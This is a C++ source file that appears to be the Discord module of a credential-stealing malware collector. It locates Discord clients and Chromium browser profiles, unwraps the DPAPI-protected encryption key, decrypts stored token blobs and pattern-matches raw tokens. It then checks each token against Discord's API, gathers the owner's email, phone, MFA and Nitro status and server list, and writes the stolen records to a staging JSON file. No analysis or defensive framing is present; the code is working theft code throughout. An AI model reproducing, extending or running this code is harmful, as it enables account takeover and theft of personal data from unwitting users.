#include "collector.hpp"

// ---------- Discord ----------

bool is_wordchar(unsigned char c) { return std::isalnum(c) || c == '_' || c == '-'; }

static size_t discord_word_run(const Bytes& data, size_t at, size_t cap) {
    size_t n = 0;
    while (n < cap && at + n < data.size() && is_wordchar(data[at + n])) ++n;
    return n;
}

std::vector<Bytes> find_tokens(const Bytes& data) {
    std::vector<Bytes> out;
    static const Bytes mfa = {'m', 'f', 'a', '.'};
    for (size_t i = 0; i < data.size(); ++i) {
        if (i + 4 <= data.size() && std::equal(mfa.begin(), mfa.end(), data.begin() + i) &&
            discord_word_run(data, i + 4, 84) == 84) {
            out.push_back(Bytes(data.begin() + i, data.begin() + i + 88));
            i += 87;
            continue;
        }
        if (!is_wordchar(data[i])) continue;
        size_t first_run = discord_word_run(data, i, 26);
        for (int first = 26; first >= 24; --first) {
            if (first_run < (size_t)first) continue;
            size_t p = i + (size_t)first;
            if (p >= data.size() || data[p] != '.') continue;
            if (discord_word_run(data, p + 1, 6) != 6) continue;
            size_t q = p + 7;
            if (q >= data.size() || data[q] != '.') continue;
            size_t last = discord_word_run(data, q + 1, 110);
            if (last >= 25) {
                out.push_back(Bytes(data.begin() + i, data.begin() + q + 1 + last));
                i = q + last;
            }
            break;
        }
    }
    return out;
}

Bytes discord_key(const fs::path& root) {
    fs::path state = root / "Local State";
    std::error_code ec;
    if (!fs::exists(state, ec)) return {};
    J obj = parse_json_file(state);
    const J* oc = obj.get("os_crypt");
    std::string enc = jstr(oc, "encrypted_key");
    if (enc.empty()) return {};
    Bytes raw = b64decode(enc);
    if (raw.size() < 5 || std::memcmp(raw.data(), "DPAPI", 5)) return {};
    Bytes key = dpapi_unprotect(Bytes(raw.begin() + 5, raw.end()));
    if (key.size() == 32) { logmsg("discord key/" + root.filename().string() + ": DPAPI ok"); return key; }
    return {};
}

std::vector<std::pair<fs::path, std::string>> discord_targets() {
    std::vector<std::pair<fs::path, std::string>> targets;
    static const std::vector<std::string> dirs = {"Discord", "discordcanary", "discordptb", "lightcord", "BetterDiscord", "Vencord"};
    std::error_code ec;
    for (const auto& name : dirs) {
        fs::path root = ROAM / name;
        if (!fs::is_directory(root, ec)) continue;
        for (const char* rel : {"Local Storage/leveldb", "Session Storage", "IndexedDB"}) {
            fs::path path = root / rel;
            if (fs::is_directory(path, ec)) targets.push_back({path, name + "/" + rel});
        }
        fs::path token = root / "token";
        if (fs::exists(token, ec)) targets.push_back({root, name + "/token"});
    }
    for (const auto& spec : CHROMIUM_SPECS) {
        auto roots = browser_roots_for_spec(spec);
        for (size_t index = 0; index < roots.size(); ++index) {
            std::string label = roots.size() == 1 ? spec.name : spec.name + std::to_string(index + 1);
            for (const auto& prof : profiles(roots[index])) {
                fs::path path = prof / "Local Storage" / "leveldb";
                if (fs::is_directory(path, ec))
                    targets.push_back({path, label + "/" + prof.filename().string() + "/Local Storage/leveldb"});
            }
        }
    }
    return targets;
}

// ---------- token validation ----------

struct DiscordHttpReply {
    int status = 0;
    std::string body;
    bool ok = false;
};

static HINTERNET discord_session = nullptr;
static HINTERNET discord_connect = nullptr;

static bool discord_http_open() {
    if (discord_session && discord_connect) return true;
    if (discord_session) {
        WinHttpCloseHandle(discord_session);
        discord_session = nullptr;
    }
    discord_session = WinHttpOpen(L"Mozilla/5.0 (Windows NT 10.0; Win64; x64) DiscordTokenCheck/1.0",
                                  WINHTTP_ACCESS_TYPE_AUTOMATIC_PROXY, WINHTTP_NO_PROXY_NAME,
                                  WINHTTP_NO_PROXY_BYPASS, 0);
    if (!discord_session) return false;
    WinHttpSetTimeouts(discord_session, 5000, 5000, 10000, 20000);
    discord_connect = WinHttpConnect(discord_session, L"discord.com", INTERNET_DEFAULT_HTTPS_PORT, 0);
    if (!discord_connect) {
        WinHttpCloseHandle(discord_session);
        discord_session = nullptr;
        return false;
    }
    return true;
}

static void discord_http_close() {
    if (discord_connect) WinHttpCloseHandle(discord_connect);
    if (discord_session) WinHttpCloseHandle(discord_session);
    discord_connect = nullptr;
    discord_session = nullptr;
}

struct TokenInfo {
    std::string status = "-";
    std::string id = "-";
    std::string username = "-";
    std::string global_name = "-";
    std::string discriminator = "-";
    std::string email = "-";
    std::string phone = "-";
    std::string mfa = "-";
    std::string premium = "-";
    std::string locale = "-";
    std::string verified = "-";
    std::string bot = "-";
    std::string avatar = "-";
    std::string created = "-";
    std::vector<std::pair<std::string, std::string>> guilds;
};

static std::wstring ascii_wide(const std::string& s) {
    return std::wstring(s.begin(), s.end());
}

static DiscordHttpReply discord_api_get(const std::string& path, const std::string& token) {
    DiscordHttpReply reply;
    if (!discord_http_open()) return reply;

    std::wstring wpath = ascii_wide(path);
    HINTERNET request = WinHttpOpenRequest(discord_connect, L"GET", wpath.c_str(), nullptr, WINHTTP_NO_REFERER,
                                           WINHTTP_DEFAULT_ACCEPT_TYPES, WINHTTP_FLAG_SECURE);
    if (!request) return reply;

    std::wstring auth = L"Authorization: " + ascii_wide(token);
    std::wstring accept = L"Accept: application/json";
    WinHttpAddRequestHeaders(request, auth.c_str(), (DWORD)-1, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);
    WinHttpAddRequestHeaders(request, accept.c_str(), (DWORD)-1, WINHTTP_ADDREQ_FLAG_ADD | WINHTTP_ADDREQ_FLAG_REPLACE);

    BOOL sent = WinHttpSendRequest(request, WINHTTP_NO_ADDITIONAL_HEADERS, 0, WINHTTP_NO_REQUEST_DATA, 0, 0, 0);
    if (sent) sent = WinHttpReceiveResponse(request, nullptr);
    if (sent) {
        DWORD status = 0, len = sizeof(status);
        if (WinHttpQueryHeaders(request, WINHTTP_QUERY_STATUS_CODE | WINHTTP_QUERY_FLAG_NUMBER,
                                WINHTTP_HEADER_NAME_BY_INDEX, &status, &len, WINHTTP_NO_HEADER_INDEX))
            reply.status = (int)status;
        DWORD available = 0;
        while (WinHttpQueryDataAvailable(request, &available) && available) {
            std::string chunk(available, '\0');
            DWORD read = 0;
            if (!WinHttpReadData(request, chunk.data(), available, &read)) break;
            reply.body.append(chunk.data(), read);
        }
        reply.ok = true;
    }

    WinHttpCloseHandle(request);
    return reply;
}

static std::string json_field(const J* obj, const char* key) {
    std::string value = jstr(obj, key);
    return value.empty() ? "-" : value;
}

static std::string json_number(const J* obj, const char* key) {
    const J* value = obj ? obj->get(key) : nullptr;
    if (!value) return "";
    if (value->type == J::Num || value->type == J::Str) return value->s;
    if (value->type == J::Bool) return value->b ? "1" : "0";
    return "";
}

static std::string json_bool(const J* obj, const char* key) {
    const J* value = obj ? obj->get(key) : nullptr;
    if (!value) return "-";
    if (value->type == J::Bool) return value->b ? "yes" : "no";
    std::string text = value->str();
    if (text == "true") return "yes";
    if (text == "false") return "no";
    return "-";
}

static std::string premium_label(const std::string& value) {
    if (value == "0") return "none";
    if (value == "1") return "nitro_classic";
    if (value == "2") return "nitro";
    if (value == "3") return "nitro_basic";
    return value.empty() ? "-" : value;
}

static std::string snowflake_time(const std::string& value) {
    try {
        unsigned long long id = std::stoull(value);
        unsigned long long ms = (id >> 22) + 1420070400000ULL;
        std::time_t t = (std::time_t)(ms / 1000ULL);
        std::tm tm{};
        gmtime_s(&tm, &t);
        char buf[64]{};
        std::strftime(buf, sizeof(buf), "%Y-%m-%d %H:%M:%S", &tm);
        return buf;
    } catch (...) { return "-"; }
}

static std::string avatar_url(const std::string& id, const std::string& hash) {
    if (hash.empty() || hash == "-") return "-";
    std::string ext = hash.rfind("a_", 0) == 0 ? "gif" : "png";
    return "https://cdn.discordapp.com/avatars/" + id + "/" + hash + "." + ext + "?size=128";
}

static std::string status_label(const DiscordHttpReply& reply) {
    if (!reply.ok) return "network_error";
    if (reply.status == 200) return "valid";
    if (reply.status == 401 || reply.status == 403) return "invalid";
    if (reply.status == 429) return "rate_limited";
    return "http_" + std::to_string(reply.status);
}

static std::vector<std::pair<std::string, std::string>> guild_list(const std::string& token) {
    std::vector<std::pair<std::string, std::string>> guilds;
    std::string after;
    for (int page = 0; page < 20; ++page) {
        std::string path = "/api/v10/users/@me/guilds?limit=200";
        if (!after.empty()) path += "&after=" + after;
        DiscordHttpReply reply = discord_api_get(path, token);
        if (reply.status != 200) break;
        J obj = parse_json_text(reply.body);
        if (obj.type != J::Arr || obj.arr.empty()) break;
        for (const auto& item : obj.arr) {
            std::string name = jstr(&item, "name");
            std::string id = jstr(&item, "id");
            if (!name.empty() || !id.empty()) guilds.push_back({name.empty() ? "-" : name, id.empty() ? "-" : id});
        }
        if (obj.arr.size() < 200) break;
        after = jstr(&obj.arr.back(), "id");
        if (after.empty()) break;
    }
    return guilds;
}

static TokenInfo inspect_token(const std::string& token) {
    TokenInfo info;
    DiscordHttpReply user = discord_api_get("/api/v10/users/@me", token);
    info.status = status_label(user);
    if (user.status != 200) return info;

    J obj = parse_json_text(user.body);
    if (!obj.get("id")) { info.status = "bad_response"; return info; }

    info.id = json_field(&obj, "id");
    info.username = json_field(&obj, "username");
    std::string global = jstr(&obj, "global_name");
    info.global_name = global.empty() ? "-" : global;
    std::string disc = jstr(&obj, "discriminator");
    info.discriminator = disc.empty() || disc == "0" ? "-" : disc;
    info.email = json_field(&obj, "email");
    info.phone = json_field(&obj, "phone");
    info.mfa = json_bool(&obj, "mfa_enabled");
    info.premium = premium_label(json_number(&obj, "premium_type"));
    info.locale = json_field(&obj, "locale");
    info.verified = json_bool(&obj, "verified");
    info.bot = json_bool(&obj, "bot");
    info.avatar = avatar_url(info.id, jstr(&obj, "avatar"));
    info.created = snowflake_time(info.id);
    info.guilds = guild_list(token);
    return info;
}

int collect_discord(const fs::path& stage, const std::vector<Bytes>& browser_keys) {
    std::vector<Bytes> keys;
    for (const std::string& name : {"Discord", "discordcanary", "discordptb", "lightcord", "BetterDiscord", "Vencord"}) {
        Bytes key = discord_key(ROAM / name);
        add_key(keys, key);
    }
    for (const auto& key : browser_keys) add_key(keys, key);
    logmsg("discord key pool: " + std::to_string(keys.size()));
    std::vector<std::vector<std::string>> rows;
    std::unordered_set<std::string> seen;
    static const Bytes prefix = {'d','Q','w','4','w','9','W','g','X','c','Q',':'};
    for (const auto& [root, label] : discord_targets()) {
        std::vector<fs::path> files;
        std::error_code ec;
        int cap = 800;
        for (fs::recursive_directory_iterator it(root, ec), end; it != end && !ec && cap > 0; it.increment(ec)) {
            const auto& p = it->path();
            if (!fs::is_regular_file(p)) continue;
            std::string ext = p.extension().string();
            if (ext != ".log" && ext != ".ldb" && ext != ".json" && p.filename().string() != "token") continue;
            files.push_back(p);
            --cap;
        }
        for (const auto& f : files) {
            std::ifstream in(f, std::ios::binary);
            Bytes data((std::istreambuf_iterator<char>(in)), std::istreambuf_iterator<char>());
            auto add = [&](const Bytes& token) {
                std::string text(token.begin(), token.end());
                if (!text.empty() && !seen.count(text)) { seen.insert(text); rows.push_back({label, text}); }
            };
            for (const auto& token : find_tokens(data)) add(token);
            size_t pos = 0;
            while (true) {
                size_t i = 0;
                bool found = false;
                for (size_t k = pos; k + prefix.size() <= data.size(); ++k)
                    if (std::equal(prefix.begin(), prefix.end(), data.begin() + k)) { i = k; found = true; break; }
                if (!found) break;
                pos = i + prefix.size();
                size_t end = pos;
                while (end < data.size() && data[end] != '"') ++end;
                if (end >= data.size()) end = std::min(pos + 512, data.size());
                std::string b64(data.begin() + pos, data.begin() + end);
                std::string value = decrypt_blob(b64decode(b64), keys);
                if (value.empty() || value.rfind("hex:", 0) == 0 || value.rfind("base64:", 0) == 0) continue;
                for (const auto& token : find_tokens(Bytes(value.begin(), value.end()))) add(token);
            }
        }
    }

    struct ValidToken {
        std::string source;
        std::string token;
        TokenInfo info;
    };
    std::vector<ValidToken> valid_tokens;
    for (const auto& row : rows) {
        if (row.size() < 2) continue;
        TokenInfo info = inspect_token(row[1]);
        if (info.status == "valid") valid_tokens.push_back({row[0], row[1], info});
    }
    discord_http_close();

    std::stable_sort(valid_tokens.begin(), valid_tokens.end(), [](const auto& a, const auto& b) {
        int cmp = natural_cmp(a.info.username, b.info.username);
        if (cmp) return cmp < 0;
        cmp = natural_cmp(a.info.id, b.info.id);
        if (cmp) return cmp < 0;
        return natural_cmp(a.source, b.source) < 0;
    });

    auto field = [](const char* key, const std::string& value, size_t indent) {
        return std::string(indent, ' ') + json_string(key) + ": " +
               json_string(safe_text(value.empty() ? "-" : value));
    };
    std::string payload = "{\r\n  \"count\": " + std::to_string(valid_tokens.size()) +
                          ",\r\n  \"tokens\": [";
    if (!valid_tokens.empty()) {
        payload += "\r\n";
        for (size_t i = 0; i < valid_tokens.size(); ++i) {
            const auto& entry = valid_tokens[i];
            const TokenInfo& info = entry.info;
            std::vector<std::pair<const char*, std::string>> fields = {
                {"source", entry.source}, {"token", entry.token},
                {"status", info.status}, {"id", info.id},
                {"username", info.username}, {"global_name", info.global_name},
                {"discriminator", info.discriminator}, {"email", info.email},
                {"phone", info.phone}, {"mfa", info.mfa}, {"premium", info.premium},
                {"locale", info.locale}, {"verified", info.verified}, {"bot", info.bot},
                {"avatar", info.avatar}, {"created", info.created},
            };
            payload += "    {\r\n";
            for (const auto& f : fields)
                payload += field(f.first, f.second, 6) + ",\r\n";

            std::vector<std::pair<std::string, std::string>> guilds = info.guilds;
            std::stable_sort(guilds.begin(), guilds.end(), [](const auto& a, const auto& b) {
                int cmp = natural_cmp(a.first, b.first);
                if (cmp) return cmp < 0;
                return natural_cmp(a.second, b.second) < 0;
            });
            payload += "      \"guilds\": [";
            if (guilds.empty()) {
                payload += "]\r\n";
            } else {
                payload += "\r\n";
                for (size_t g = 0; g < guilds.size(); ++g) {
                    payload += "        {\r\n" + field("name", guilds[g].first, 10) + ",\r\n" +
                               field("id", guilds[g].second, 10) + "\r\n        }";
                    if (g + 1 < guilds.size()) payload += ",";
                    payload += "\r\n";
                }
                payload += "      ]\r\n";
            }
            payload += "    }";
            if (i + 1 < valid_tokens.size()) payload += ",";
            payload += "\r\n";
        }
    }
    payload += "  ]\r\n}\r\n";
    write_json_file(stage / "discord.json", payload);
    logmsg("discord valid tokens: " + std::to_string(valid_tokens.size()));
    return (int)valid_tokens.size();
}
